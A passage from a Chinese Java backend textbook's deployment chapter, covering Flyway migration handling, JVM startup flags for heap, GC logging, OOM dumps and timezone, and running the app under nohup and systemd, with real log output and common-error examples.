| `V2.1__add_index.sql` | 版本化迁移 | 版本号可以带小数点； `V2_1__` 等价于 2.1 |
| `R__demo_products.sql` | 可重复迁移 | 没有版本号；内容变化后重新执行，排在所有版本化迁移之后 |
| `U2__xxx.sql` | 撤销迁移 | 只有 Flyway 付费版支持，社区版没有“回退” |

版本号必须唯一并且递增。默认情况下，新脚本的版本号必须大于数据库中已执行的最大版本，否则 Flyway 会报错（ `outOfOrder` 默认关闭）。团队并行开发时，两个人各写了一个 `V5` ，合并后 Flyway 会因为版本号 重复而拒绝启动，所以有的团队改用时间戳做版本号，例如 `V20261102_1030__add_coupon_table.sql` 。 本章工程的三个版本化脚本对应 MiniMall 标准表结构的演进： `V1__init.sql` 建立第 19 章 19.12 节设计的 全部表（ `products` 暂不含 `merchant_id` ）， `V2__add_products_merchant_id.sql` 在引入商家功能（第 42 章 的资源归属）时补上这一列和索引， `V3__init_roles.sql` 写入系统运行必需的三个角色：

`src/main/resources/db/migration/V2__add_products_merchant_id.sql` **SQL**

`-- V2`_：引入商家功能，商品归属到商家（第_`  42  `_章的资源归属）_ `ALTER TABLE products`

```
    ADD COLUMN merchant_id BIGINT NULL AFTER category_id,    ADD KEY idx_products_merchant (merchant_id);
```

### 重要说明 参考数据与演示数据要分开

### 角色、权限、字典这类“每个环境都一样、系统离开它就不能运行”的参考数据，适合放进版本化迁移 （ `V3__init_roles.sql` ）。商品、订单这类业务数据由用户在生产中产生，绝不能写进迁移。本地开发

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

### 需要的演示数据放在单独的目录 db/demo/ 中，写成可重复迁移 R\_\_demo\_products.sql （用 INSERT ... AS new ON DUPLICATE KEY UPDATE 保证可以反复执行），只有 application-dev.yml 把这个目录加 进 spring.flyway.locations 。

## 52.4.5 第一次迁移与 flyway\_schema\_history MUST KNOW

### 笔者对一个空库 book\_ch52 第一次启动 prod profile 的应用（为了让后面的实验有商品可查，通过环境变量 SPRING\_FLYWAY\_LOCATIONS 额外加入了 db/demo 目录；此后对这个库的实验都沿用这组 locations，原因见

### 52.4.9 节最后的常见错误），日志中 Flyway 的输出（真实输出，省略了时间和线程列）：

JdbcTableSchemaHistory : Schema history table \`book\_ch52\`.\`flyway\_schema\_history\` does not exist yet DbValidate : Successfully validated 4 migrations (execution time 00:00.038s) JdbcTableSchemaHistory : Creating Schema History table \`book\_ch52\`.\`flyway\_schema\_history\` ... DbMigrate : Current version of schema \`book\_ch52\`: \<\< Empty Schema \>\>

DbMigrate : Migrating schema \`book\_ch52\` to version "1 - init" DbMigrate : Migrating schema \`book\_ch52\` to version "2 - add products merchant id" DbMigrate : Migrating schema \`book\_ch52\` to version "3 - init roles"

DbMigrate : Migrating schema \`book\_ch52\` with repeatable migration "demo products" DbMigrate : Successfully applied 4 migrations to schema \`book\_ch52\`, now at version v3 (execution time 00:00.263s)

### （为了排版，Logger 名只保留了最后一段。）再查询历史表（真实输出）：

**SQL**

SELECT version, script, checksum, installed\_by, execution\_time AS ms, success FROM flyway\_schema\_history ORDER BY installed\_rank;

+---------+----------------------------------+-------------+---------------+-----+---------+ \| version \| script \| checksum \| installed\_by \| ms \| success \| +---------+----------------------------------+-------------+---------------+-----+---------+ \| 1 \| V1\_\_init.sql \| 2041667046 \| ch52\_migrator \| 212 \| 1 \| \| 2 \| V2\_\_add\_products\_merchant\_id.sql \| -1613463429 \| ch52\_migrator \| 39 \| 1 \| \| 3 \| V3\_\_init\_roles.sql \| -906894494 \| ch52\_migrator \| 5 \| 1 \| \| NULL \| R\_\_demo\_products.sql \| 1465854779 \| ch52\_migrator \| 7 \| 1 \| +---------+----------------------------------+-------------+---------------+-----+---------+

每一行就是一次迁移： installed\_rank 是执行顺序； version 为空的是可重复迁移； description 列（这里 没有选出）就是日志里的 init 、 add products merchant id ； checksum 是脚本内容的 CRC32 校验值； installed\_by 是执行迁移的数据库账号； execution\_time 单位为毫秒； success 为 1 表示成功。之后每次 启动，Flyway 都先拿本地脚本和这张表对账，第二个实例启动时的日志是：

o.f.core.internal.command.DbMigrate : Current version of schema \`book\_ch52\`: 3 o.f.core.internal.command.DbMigrate : Schema \`book\_ch52\` is up to date. No migration necessary.

日志中还有一行 WARN： Flyway upgrade recommended: MySQL 8.4 is newer than this version of Flyway and support has not been tested. The latest supported version of MySQL is 8.1. 这是 Flyway 11.7.2 的保守提示，本章的全部迁移都在 MySQL 8.4 上执行成功。如果团队希望消除它，可以在 pom.xml 中用 \<flyway.version\> 属性升级 Flyway，但要像升级任何依赖一样先在测试环境验证。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

### 52.4.6 改了已执行的脚本：checksum 校验失败 MUST KNOW

假设 1.0.1 版本需要把用户名从 50 个字符放宽到 64 个，一位同事直接修改了 `V1__init.sql` ：

**SQL**

`     username      VARCHAR `(`64`) `NOT NULL`, ` --  `_原来是_`  VARCHAR(50) `

打包后在已经执行过 V1 的库上启动，应用拒绝启动（真实输出，节选）：

```
Caused by: org.flywaydb.core.api.exception.FlywayValidateException: Validate failed:    Migrations have failed validation
Migration checksum mismatch for migration version 1-> Applied to database : 2041667046
-> Resolved locally    : 1922496475
Either revert the changes to the migration, or run repair to update the schema history.
```

笔者又试了只修改第一行注释、SQL 一个字都不动，同样失败，本地校验值变成了 `1676404403` 。Flyway 不 理解 SQL 的语义，它只比较内容。

为什么要这么严格？因为生产库是按**旧内容**建出来的， `username` 仍然是 50 个字符。如果 Flyway 放行，代 码以为是 64，库里实际是 50，新建的测试环境却是 64，三处各不相同，这正是版本管理要消灭的状况。正 确的做法是把 `V1__init.sql` 改回原样，把变更写成一个新的迁移：

`src/main/resources/db/migration/V4__widen_users_username.sql` **SQL**

```
ALTER TABLE users MODIFY username VARCHAR(64) NOT NULL;
```

**常见错误** **修改已经执行过的迁移脚本**

**错误写法**：发现 `V1__init.sql` 里某个字段长度不合适，直接改 V1，“反正还没上线多久”。

**后果**：所有已经执行过 V1 的环境（同事的本地库、测试库、生产库）都会在下次启动时报 `Migration` `checksum mismatch` ，应用起不来；如果有人用 `repair` 强行让校验通过，库里的真实结构与脚本描述就 永远对不上了。

**正确写法**：已经在任何共享环境执行过的脚本，一律视为只读。新的变更写进新的版本号 （ `V4__...` ）。 `repair` 只用于你完全清楚原因的场景，例如只是修改了注释、并确认所有环境的结构一 致，它会把历史表中的校验值更新为本地脚本的值。

### 52.4.7 为什么不能手工改生产库表结构 MUST KNOW

“只是加个索引，直接在生产执行一下更快。”这样做的后果不会马上出现，而是在之后的某一天：

- **结构漂移（Schema Drift）**：历史表说生产是 v3，实际多了一个索引；用脚本新建的环境没有这个索

引，压测结论不能代表生产。

- **下一次迁移冲突**：有人后来写了 `V5__add_index_orders_paid_at.sql` ，在生产执行时报 `Duplicate key`

`name` ，发布中断。

- **无法追溯**：谁、什么时候、为什么加的？没有评审，没有记录，也无法在其他环境重放。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**开发者思维** **线上故障时，能不能手工改？** 故障中可能真的需要立刻加一个索引止血。即使这样，也要坚持两件事：SQL 先写成迁移脚本，在 staging 上用同样的数据量执行一遍；然后走加急的发布流程上线，而不是只在生产执行。如果情况紧 急到已经手工执行了，事后必须补一个与之等价的迁移脚本，并由 DBA 记录在案，确保“脚本描述的结 构”和“生产的真实结构”重新一致。工具的价值来自“所有变更都经过它”，一次例外就足以让它失 去可信度。

### 52.4.8 迁移失败了怎么办 SHOULD KNOW

**调试训练** **迁移执行了一半，应用再也起不来了** **现象（Symptom）**：换一个场景：1.0.1 版本新增的迁移是 V4\_\_add\_products\_sales\_count.sql （演示 用：给商品加销量列并建索引，MiniMall 标准表结构中没有这一列）。部署后应用启动失败；修好脚本 重新部署，还是起不来。

**V4\_\_add\_products\_sales\_count.sql（有错误的版本）** **SQL** ALTER TABLE products ADD COLUMN sales\_count INT NOT NULL DEFAULT 0;

CREATE INDEX idx\_products\_sales\_count ON product (sales\_count);

**错误信息（Error Message）**：第一次启动（真实输出，节选）：

ERROR ... o.f.core.internal.command.DbMigrate : Migration of schema \`book\_ch52\` to version "4 - add products sales count" failed! Please restore backups and roll back database and code! SQL State : 42S02

Error Code : 1146 Message : Table 'book\_ch52.product' doesn't exist

Location : db/migration/V4\_\_add\_products\_sales\_count.sql (...) Line : 2

把表名改成 products 后第二次启动：

Detected failed migration to version 4 (add products sales count). Please remove any half-completed changes then run repair to fix the schema history.

**可能原因（Possible Causes）**：1. 脚本本身有错；2. 历史表中留下了失败记录；3. 失败的脚本已经执 行了一部分。

**排查过程（Investigation）**：1. 查历史表，第 5 行是 4 \| add products sales count \| success = 0 。2. 查表结构： SHOW COLUMNS FROM products LIKE 'sales\_count' 返回了一行，第一条 ALTER 已经 生效。

**根本原因（Root Cause）**：MySQL 的 DDL 语句会隐式提交，不能放在事务中回滚（PostgreSQL 可 以）。第一条语句成功、第二条失败，库就停在了“一半”的状态，Flyway 无法替你撤销，只能记下失 败并拒绝继续。

**修复（Fix）**：先手工清理半完成的变更 ALTER TABLE products DROP COLUMN sales\_count; ，再执行 repair 删除失败记录，最后重新迁移。没有 Flyway 命令行工具时，可以临时用一个只在指定 profile 下生效的迁移策略：

**config/FlywayRepairConfig.java（一次性工具，用完即删）** **Java** @Configuration

@Profile("flyway-repair")

| Java 后端开发完整自学教材 · 第四卷 |  | 第 52 章 部署上线 |
| --- | --- | --- |
| public class FlywayRepairConfig |  { |  |
| @Bean |  |  |
| FlywayMigrationStrategy |  | repairThenMigrate() { |

 return flyway -\> { flyway.repair(); _// 删除失败记录、校正校验值_

 flyway.migrate(); };

 } }

### 以 prod,flyway-repair 启动后的真实输出（节选）：

o.f.core.internal.command.DbRepair : Successfully repaired schema history table \`book\_ch52\`.\`flyway\_schema\_history\`

 (execution time 00:00.103s). o.f.core.internal.command.DbRepair : Manual cleanup of the remaining effects of the failed migration may still be required.

o.f.core.internal.command.DbMigrate : Migrating schema \`book\_ch52\` to version "4 - add products sales count"

o.f.core.internal.command.DbMigrate : Successfully applied 1 migration to schema \`book\_ch52\`, now at version v4 (execution time 00:00.064s)

### Manual cleanup ... may still be required 正是在提醒第一步：repair 只修历史表，不碰你的表结

### 构。

### 预防（Prevention）：MySQL 上一个迁移脚本最好只做一件事（一条 DDL）；脚本先在 staging 的生 产数据副本上执行一遍；生产迁移前先备份（52.15 节）；大表的 DDL 要评估锁表时间，必要时使用在 线变更工具。

## 52.4.9 让迁移与回滚兼容 SHOULD KNOW

### 笔者在库已经是 v4 的情况下，把应用换回只认识 V1–V3 的 1.0.0 版本启动，日志如下（真实输出）：

WARN ... o.f.core.internal.command.DbMigrate : Schema \`book\_ch52\` has a version (4) that is newer than the latest available migration (3) !

INFO ... o.f.core.internal.command.DbMigrate : Schema \`book\_ch52\` is up to date. No migration necessary.

应用正常启动，商品接口照常返回。Flyway 默认忽略这种“来自未来”的迁移；旧代码能正常工作，是因为 V4 只**增加**了一个带默认值的列，旧代码根本不知道它的存在。这就是让回滚可行的关键：**每个迁移都要兼容** **上一个版本的代码**。删除列、重命名列、修改类型这类破坏性变更，要拆成“扩展—收缩 （Expand/Contract）”几步，分几个版本完成。以把 products.name 改名为 title 为例：

| **版本** | **数据库** | **代码** |
| --- | --- | --- |
| 1.1 扩展 | 新增 title 列，把 name 复制过去 | 同时写 name 和 title ，仍然读 name |
| 1.2 切换读 | 再回填一次 | 改为读 title ，仍然双写 |
| 1.3 停写旧列 | 无变化 | 只读写 title |
| 1.4 收缩 | 删除 name 列 | 不变 |

### 任何一步出问题，都可以退回上一个版本的代码，因为数据库仍然同时满足新旧两个版本。删列要等到没有任 何在线版本还在写这一列（1.4），否则滚动发布期间旧实例的写入会失败；练习 52-11 会完整地走一遍。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

Flyway 社区版没有撤销迁移，数据库层面的“回滚”只有两条路：写一个新的迁移向前修复，或者从备份恢 复。

**常见错误** **同一个库，不同的 locations** **错误写法**：预发布库曾经用 locations: classpath:db/migration,classpath:db/demo 启动过，之后换 成生产配置（只有 db/migration ）连同一个库。

**后果**：笔者复现时应用拒绝启动，真实报错： Detected applied migration not resolved locally: demo products. If you removed this migration intentionally, run repair to mark the migration as deleted. 历史表记着 R\_\_demo\_products.sql 执行过，本地却找不到这个脚本。 **正确写法**：一个库从始至终使用同一组 locations ；演示数据只进开发库。已有数据的旧库第一次接入 Flyway 时，会遇到另一条报错 Found non-empty schema(s) ... but no schema history table. Use baseline() or set baselineOnMigrate to true （笔者同样复现过），这时用一次

spring.flyway.baseline-on-migrate=true 和 baseline-version 把现状登记为基线，之后关掉。

### 52.5 JVM 与启动参数 MUST KNOW

### 52.5.1 一条生产环境的启动命令

第 15.9 节介绍过常用的 JVM 参数，这里把它们组合成 MiniMall 在 2 核 4 GB 服务器上的启动命令：

**Shell**

java -Xms1g -Xmx1g \\ -XX:+HeapDumpOnOutOfMemoryError -XX:HeapDumpPath=/var/log/minimall \\

 -XX:+ExitOnOutOfMemoryError \\ -Xlog:gc\*:file=/var/log/minimall/gc.log:utctime,uptime,level,tags:filecount=5,filesize=20m \\ -Duser.timezone=UTC -Dfile.encoding=UTF-8 \\

 -jar /opt/minimall/current/minimall.jar

所有 JVM 参数（ -X 、 -XX 、 -D ）都要写在 -jar 之前，写在后面的会被当成应用的参数（第 30.14 节）。 下面逐个解释。

### 52.5.2 堆内存：-Xms 与 -Xmx

不指定 -Xmx 时，JVM 默认把最大堆设为物理内存的 1/4。笔者的机器有 15577 MB 内存， java - XX:+PrintCommandLineFlags -version 显示 -XX:MaxHeapSize=4083559424 （约 3.8 GB）；用 -XX:MaxRAM=1g 假装只有 1 GB 内存，最大堆就变成了 268435456 （256 MB）。生产环境不要依赖这个默认值，原因有二： 服务器上还有别的进程，1/4 可能太大也可能太小；而且换一台配置不同的机器，同一个 jar 的行为就变了。 几条经验：

- **-Xms 与 -Xmx 设成一样**。堆不必在运行中扩容收缩；内存不够的问题在启动时就暴露，而不是半夜流量 高峰时。
- **堆不是进程的全部内存**。元空间、线程栈（Tomcat 默认最多 200 个线程）、直接内存、JIT 代码缓存都 在堆外。一台专门运行 MiniMall 的 4 GB 服务器，堆一般给 1～2 GB（52.5.1 节的命令取了较保守的 1

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

GB），给堆外内存、操作系统和 Nginx 留出余量；堆设得接近物理内存，进程会被 Linux 的 OOM Killer 直接杀掉（第 50 章的调试训练）。

- **容器中用百分比**： `-XX:MaxRAMPercentage=75.0` 让堆跟随容器的内存限制（第 51 章）。
- **小机器上的 GC 不一样**：CPU 少于 2 个，或者物理内存不足 1792 MB（2 GB 减去 256 MB 的余量） 时，JVM 不把这台机器当作“服务器级”，默认选择 Serial GC。笔者用 `-XX:ActiveProcessorCount=1` 模拟单核， `PrintCommandLineFlags` 的输出中出现了 `-XX:+UseSerialGC` ，而正常情况下是 - `XX:+UseG1GC` 。入门级的 1 核或 1 GB 内存的云服务器上，这一点会影响停顿时间；需要时用 - `XX:+UseG1GC` 显式指定。

**常见错误** **Xmx 忘了写单位** **错误写法**： `java -Xmx512 -jar minimall.jar` ，本意是 512 MB。

**后果**：没有单位时数值的单位是字节，JVM 直接拒绝启动，真实输出：

```
Error occurred during initialization of VMToo small maximum heap
```

另一种常见错误是只改了 `-Xmx` 忘了 `-Xms` ，例如 `-Xmx2g -Xms4g` ，报错为 `Initial heap size set to` `a larger value than the maximum heap size` 。

**正确写法**： `-Xms512m -Xmx512m` 或 `-Xms1g -Xmx1g` ，单位写 `m` 或 `g` 。

### 52.5.3 GC 日志

GC 日志记录每一次垃圾回收的时间、原因和效果，是排查“接口偶尔卡顿几百毫秒”“内存一直涨”的第一 手资料。JDK 9 起统一用 `-Xlog` 配置，格式是 `-Xlog:`要记录什么:输出到哪里:每行带什么前缀:输出选项 。上 面的命令记录所有 `gc` 开头的标签，写入文件，每行带 UTC 时间、JVM 运行时长、级别和标签，最多保留 5 个、每个 20 MB 的文件。笔者的应用启动后， `gc.log` 开头的几行初始化信息和第一次回收（真实输出，节 选）：

```
[2026-11-02T01:42:29.028+0000][0.036s][info][gc     ] Using G1
[2026-11-02T01:42:29.032+0000][0.040s][info][gc,init] Version: 21.0.12.1+1-LTS (release)[2026-11-02T01:42:29.033+0000][0.041s][info][gc,init] Heap Max Capacity: 256M
...
[2026-11-02T01:42:29.803+0000][0.811s][info][gc          ] GC(0) Pause Young (Normal)
    (G1 Evacuation Pause) 23M->2M(256M) 5.735ms
```

最后一行的意思是：第 0 次 GC 是一次 Young GC，回收前堆中有 23 MB 对象，回收后剩 2 MB，堆总容量 256 MB，应用停顿了 5.735 毫秒。如果你看到 Full GC 频繁出现，或者每次回收后剩余的内存越来越多，就 要怀疑内存泄漏（第 15.8 节）。

一个小发现：笔者第一次用的装饰器是 `time` ，尽管加了 `-Duser.timezone=UTC` ，GC 日志的时间仍然是 `+0800` ，因为统一日志使用操作系统的时区，不看 Java 的系统属性。想让 GC 日志与应用日志都用 UTC，要 像上面那样写 `utctime` 。

### 52.5.4 OOM 时留下现场

内存溢出往往在半夜发生，等你登录服务器时，进程已经重启，现场全没了。 - `XX:+HeapDumpOnOutOfMemoryError` 让 JVM 在第一次发生 `OutOfMemoryError` 时把整个堆写成一个 `.hprof` 文

| Java 后端开发完整自学教材 · 第四卷 | 第 52 章 部署上线 |
| --- | --- |
| 件。笔者用一个故意泄漏内存的小程序验证： |  |
| **OomDemo.java** | **Java** |

import java.util.ArrayList; import java.util.List;

public class OomDemo { public static void main(String\[\] args) {

 List\<byte\[\]\> cache = new ArrayList\<\>(); while (true) {

 cache.add(new byte\[1024 \* 1024\]); _// 每次 1MB，永不释放：模拟内存泄漏_ }

 } }

**Shell**

mkdir -p dumps java -Xmx64m -XX:+HeapDumpOnOutOfMemoryError -XX:HeapDumpPath=dumps \\

 -XX:+ExitOnOutOfMemoryError OomDemo.java echo "exit code: $?"

运行结果（真实输出）：

java.lang.OutOfMemoryError: Java heap space Dumping heap to dumps\\java\_pid145956.hprof ...

Heap dump file created \[38529760 bytes in 0.052 secs\] Terminating due to java.lang.OutOfMemoryError: Java heap space

exit code: 3

HeapDumpPath 指向一个已经存在的目录时，文件名为 java\_pid进程号.hprof ；目录不存在时，JVM 会把这 个路径当作文件名（笔者不先建 dumps 目录再运行，输出变成 Dumping heap to dumps ... ，得到的是一个 名为 dumps 的文件），所以上面先建好了目录。拿到文件后用 Eclipse MAT 或 VisualVM 打开，找出谁占了 内存（第 15.10 节）。 -XX:+ExitOnOutOfMemoryError 让进程在 OOM 后立即退出（退出码 3）：Web 应用 中某个请求线程 OOM 并不会让 JVM 退出，剩下的线程可能在内存耗尽的状态下半死不活地继续接请求；与 其如此，不如干脆退出，由 systemd 的 Restart=on-failure 重新拉起一个干净的进程（52.6.3 节）。

**警告** **堆转储文件就是一份内存快照，要按敏感数据对待** .hprof 文件包含 OOM 那一刻堆中的所有对象：用户的手机号、地址、正在处理的订单、数据库连接 字符串，甚至内存中的 JWT 密钥和令牌。不要把它随手拷到个人电脑或发到群里；分析完立即删除；目 录权限只对应用用户和管理员开放。另外，堆转储的大小接近当时已用的堆，2 GB 的堆可能写出接近 2 GB 的文件，要确认 HeapDumpPath 所在磁盘有足够空间。第 54 章还会提醒：Actuator 的 heapdump 端 点能远程下载同样的文件，绝不能暴露到公网。

### 52.5.5 时区：-Duser.timezone=UTC

**调试训练** **同一时刻，Java 和数据库差了 8 小时** **现象（Symptom）**：订单的 created\_at （数据库默认值 CURRENT\_TIMESTAMP ）是 02:01，同一个请求 中用 LocalDateTime.now() 写入的 paid\_at 却是 10:01，看起来“付款比下单晚了 8 小时”。本地开 发从来没有出现过。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**错误信息（Error Message）**：没有报错。笔者用诊断接口 `/api/debug/time` 同时读取 Java 和 MySQL 的“现在”，不加 `-Duser.timezone` 启动时（真实输出）：

**JSON**

```
{"jvmTimeZone":"Asia/Singapore","javaNow":"2026-11-02T10:01:43", "dbSessionTimeZone":"+00:00","dbNow":"2026-11-02T02:01:43"}
```

**可能原因（Possible Causes）**：1. JVM 默认时区与数据库会话时区不同；2. JDBC 连接参数 `serverTimezone` 与库的时区不一致；3. 前端或接口把时间按本地时区再转了一次。 **排查过程（Investigation）**：1. 诊断接口显示 JVM 时区是 `Asia/Singapore` （笔者的电脑设置为 UTC+8，与北京时间相同），MySQL 会话时区是 `+00:00` 。2. `LocalDateTime` 没有时区， `LocalDateTime.now()` 取的是 JVM 默认时区的钟面时间； `NOW()` 取的是数据库会话时区的钟面时间。 两个钟面差 8 小时，写进同一种 `DATETIME` 列就差了 8 小时（第 13.11 节）。3. JVM 的默认时区来自 操作系统：国内云服务器的镜像通常是 `Asia/Shanghai` ，Docker 基础镜像通常是 UTC，开发者的电脑 又是另一种，所以“本地正常、上线就错”或者“换成容器就错”。

**根本原因（Root Cause）**：应用与数据库没有统一时区。 **修复（Fix）**：按本书约定，应用、数据库连接、数据库都使用 UTC。启动参数加上 - `Duser.timezone=UTC` （或设置环境变量 `TZ=UTC` ），JDBC URL 保持 `serverTimezone=UTC` ，MySQL 设 置 `default-time-zone='+00:00'` 。修复后同一接口的真实输出：

**JSON**

```
{"jvmTimeZone":"UTC","javaNow":"2026-11-02T01:25:22",
 "dbNow":"2026-11-02T01:25:22","dbSessionTimeZone":"+00:00"}
```

启动日志的时间戳也从 `2026-11-02T09:21:08.096+08:00` 变成了 `2026-11-02T01:24:34.141Z` ，结尾的 `Z` 是确认时区的最快方法。

**预防（Prevention）**：时区写进 systemd 单元文件或 Dockerfile，而不是依赖服务器的系统设置；存 储一律 UTC，只在展示给用户时按用户时区转换；上线检查清单中加一项“看启动日志的时间戳是否以 Z 结尾”。

### 52.5.6 编码：-Dfile.encoding

JDK 18 起（JEP 400），Java 的默认字符集固定为 UTF-8，不再跟随操作系统。笔者的 Windows 是英文系 统， `native.encoding` 是 `Cp1252` ，但应用的 `Charset.defaultCharset()` 仍然是 `UTF-8` ；加上 - `Dfile.encoding=COMPAT` 才会退回到 `Cp1252` 。所以在 JDK 21 上， `-Dfile.encoding=UTF-8` 主要起两个作 用：明确表达意图，以及防止有人从旧脚本里抄来 `COMPAT` 。

需要留意的是控制台： `System.out` 使用跟随终端和区域设置的 `stdout.encoding` 。Spring Boot 的日志会自 己选择字符集（第 36.5.6 节），但直接 `System.out.println` 的中文在非 UTF-8 区域设置的服务器上可能变 成问号；设置 `LANG=C.UTF-8` 、业务代码不用 `System.out` 即可避开。

### 52.5.7 确认参数真的生效

参数写进脚本不等于生效：写错位置、被覆盖、拼写错误都可能让它“静悄悄”地失效。启动后用三种方法核 对：

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**Shell**

jcmd \<PID\> VM.flags _# 最终生效的 -XX 参数_ jcmd \<PID\> VM.system\_properties _# 系统属性，如 user.timezone_

curl -s http://127.0.0.1:8080/api/debug/runtime _# 本章的诊断接口_

笔者对按 52.5.1 节参数启动的进程执行 jcmd 76264 VM.flags ，从输出中筛出的几项（真实输出）：

-XX:+ExitOnOutOfMemoryError -XX:+HeapDumpOnOutOfMemoryError

-XX:HeapDumpPath=logs -XX:InitialHeapSize=268435456

-XX:MaxHeapSize=268435456 -XX:+UseG1GC

诊断接口返回的 inputArguments 与命令行一一对应， "maxHeapMb":256 、 "defaultCharset":"UTF- 8" 、 "timeZone":"UTC" 说明三类参数都生效了（验证时堆用的是 256 MB）。

还有一个容易被忽略的来源：JDK 9 起， java 启动器会自动读取环境变量 JDK\_JAVA\_OPTIONS 并把内容加到 参数前面。笔者设置 JDK\_JAVA\_OPTIONS="-Xmx300m -Duser.timezone=UTC" 后执行 java -XshowSettings:vm - version ，第一行就是 NOTE: Picked up JDK\_JAVA\_OPTIONS: -Xmx300m -Duser.timezone=UTC ，最大堆显示为 300.00M 。如果线上的堆大小和单元文件对不上，先查一查这个变量（以及作用类似、对所有 JVM 工具都生 效的 JAVA\_TOOL\_OPTIONS ）。

### 52.6 进程管理演进：前台 → nohup → systemd → Docker MUST KNOW

**前台运行** 能后台跑 **nohup 加 &** 能自愈 **systemd**连环境一起打包**Docker**

关掉终端就停 崩溃无人管 生产推荐 容器化

### 52.6.1 前台运行：SSH 一断，进程就没了

刚拿到服务器时，最直接的做法是 SSH 登录后执行 java -jar minimall.jar -- spring.profiles.active=prod 。应用跑起来了，可是你一关掉终端（或者网络抖了一下），SSH 会话结束， 系统向会话中的进程发送 SIGHUP （挂断信号），应用随之退出。前台运行只适合第一次试跑，看一眼启动日 志。

### 52.6.2 nohup 与 &：能用，但不够

**Shell**

nohup java -jar minimall.jar --spring.profiles.active=prod \> app.out 2\>&1 & echo $! \> minimall.pid _# 记下进程号，停止时 kill $(cat minimall.pid)_

nohup 让进程忽略 SIGHUP ， & 让它在后台运行， \> app.out 2\>&1 把标准输出和错误输出都写进文件（第 50 章）。它解决了“关终端就停”，却留下一串问题：崩溃没人重启，开机不会自启，进程号要自己记， app.out 无限增长，环境变量取决于当时登录的 shell，进程以登录用户的身份运行、权限过大。只适合临时 调试。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

## 52.6.3 systemd：生产环境的标准答案

### systemd 是现代 Linux 发行版的初始化系统和服务管理器（第 50 章）。把应用写成一个服务单元（Service Unit），启动、停止、开机自启、崩溃重启、日志收集就都交给了它。下面是配套工程中的单元文件：

**deploy/systemd/minimall.service（安装到 /etc/systemd/system/，注释已省略）** **INI**

\[Unit\] Description=MiniMall Spring Boot Application

After=network-online.target Wants=network-online.target

\[Service\] Type=simple

User=minimall Group=minimall

WorkingDirectory=/opt/minimall EnvironmentFile=/etc/minimall/minimall.env

LogsDirectory=minimall ExecStart=/usr/bin/java \\

 -Xms1g -Xmx1g \\ -XX:+HeapDumpOnOutOfMemoryError -XX:HeapDumpPath=/var/log/minimall \\ -XX:+ExitOnOutOfMemoryError \\

 -Xlog:gc\*:file=/var/log/minimall/gc.log:utctime,uptime,level,tags:filecount=5,filesize=20m \\ -Duser.timezone=UTC -Dfile.encoding=UTF-8 \\

 -jar /opt/minimall/current/minimall.jar SuccessExitStatus=143

TimeoutStopSec=45 Restart=on-failure

RestartSec=5 LimitNOFILE=65536

NoNewPrivileges=true PrivateTmp=true

ProtectSystem=full ProtectHome=true

\[Install\] WantedBy=multi-user.target

| **指令** | **作用** |
| --- | --- |
| After 、Wants=network-online.target | 等网络就绪后再启动，避免一开机就连不上数据库 |
| User 、 Group | 用专用的无登录权限用户运行，不用 root（第 50 章） |
| EnvironmentFile | 从文件读取环境变量（52.3 节的密码与 profile）；文件由 systemd 以 root 身份读取，权限设为 600，应用用户不需要读权限 |
| LogsDirectory | 自动创建 /var/log/minimall 并把属主设为 User |
| ExecStart | 启动命令，要写绝对路径：systemd 不读登录用户的 PATH，只写程序名时只在 /usr/bin 等几个固定目录中查找，写全路径最明确（第 50 章）；行尾的 \\ 表示续行 |
| SuccessExitStatus=143 | JVM 收到 SIGTERM 后以 128+15=143 退出，告诉 systemd 这属于正常停止，否则每次停止服务都会被记成失败 |
| TimeoutStopSec=45 | 停止时先发 SIGTERM ，45 秒还没退出再发 SIGKILL ；必须大于 Spring 的优雅停机超时 30 秒 |

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

| **指令** | **作用** |
| --- | --- |
| Restart=on-failure 、RestartSec=5 | 异常退出（包括 OOM 后的退出码 3）5 秒后自动重启；正常停止不重启 |
| LimitNOFILE | 进程能打开的文件数上限，每个网络连接都占一个 |
| 最后四项 | 安全加固：禁止提权、独立的 /tmp 、 /usr 与 /etc 只读、看不到 /home |

### 安装与日常操作（示例，在 Ubuntu 24.04 上执行）：

**Shell**

sudo useradd --system --home /opt/minimall --shell /usr/sbin/nologin minimall sudo mkdir -p /opt/minimall/releases /etc/minimall

sudo install -m 600 -o root -g root minimall.env /etc/minimall/minimall.env sudo cp minimall.service /etc/systemd/system/

sudo systemctl daemon-reload _# 修改单元文件后都要执行_ sudo systemctl enable --now minimall _# 开机自启，并立即启动_

systemctl status minimall

- minimall.service - MiniMall Spring Boot Application Loaded: loaded (/etc/systemd/system/minimall.service; enabled; preset: enabled) Active: active (running) since Mon 2026-11-02 10:15:32 UTC; 2min 3s ago

 Main PID: 2345 (java) Tasks: 41 (limit: 4557)

 Memory: 412.6M (peak: 415.1M) CPU: 18.532s

 CGroup: /system.slice/minimall.service └─2345 /usr/bin/java -Xms1g -Xmx1g -XX:+HeapDumpOnOutOfMemoryError ...

### （示例输出） Active 一行最重要： active (running) 是正在运行， activating (auto-restart) 是退出后

### 等待重启（往往在反复崩溃）， failed 是已经放弃；后两种要马上用 journalctl -u minimall -n 100 -- no-pager 查看输出。

### 常见错误 把 JVM 参数放进一个变量，却写成了 ${JAVA\_OPTS}

### 错误写法：环境文件中写 JAVA\_OPTS=-Xms512m -Xmx512m ，单元文件中写 ExecStart=/usr/bin/java ${JAVA\_OPTS} -jar ... 。

### 后果：systemd 规定， ${变量} 会被替换成一个参数（保留其中的空格）， $变量 作为独立的词时才会

### 按空格拆成多个参数。于是 JVM 收到了一个叫 -Xms512m -Xmx512m 的参数，服务起不来。笔者在本机 把这两个选项作为一个参数传给 java ，真实报错：

Invalid initial heap size: -Xms512m -Xmx512m Error: Could not create the Java Virtual Machine.

Error: A fatal exception has occurred. Program will exit.

### 正确写法： ExecStart=/usr/bin/java $JAVA\_OPTS -jar /opt/minimall/current/minimall.jar ，或者像 本章的单元文件那样把参数直接写在 ExecStart 中，用 \\ 续行。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

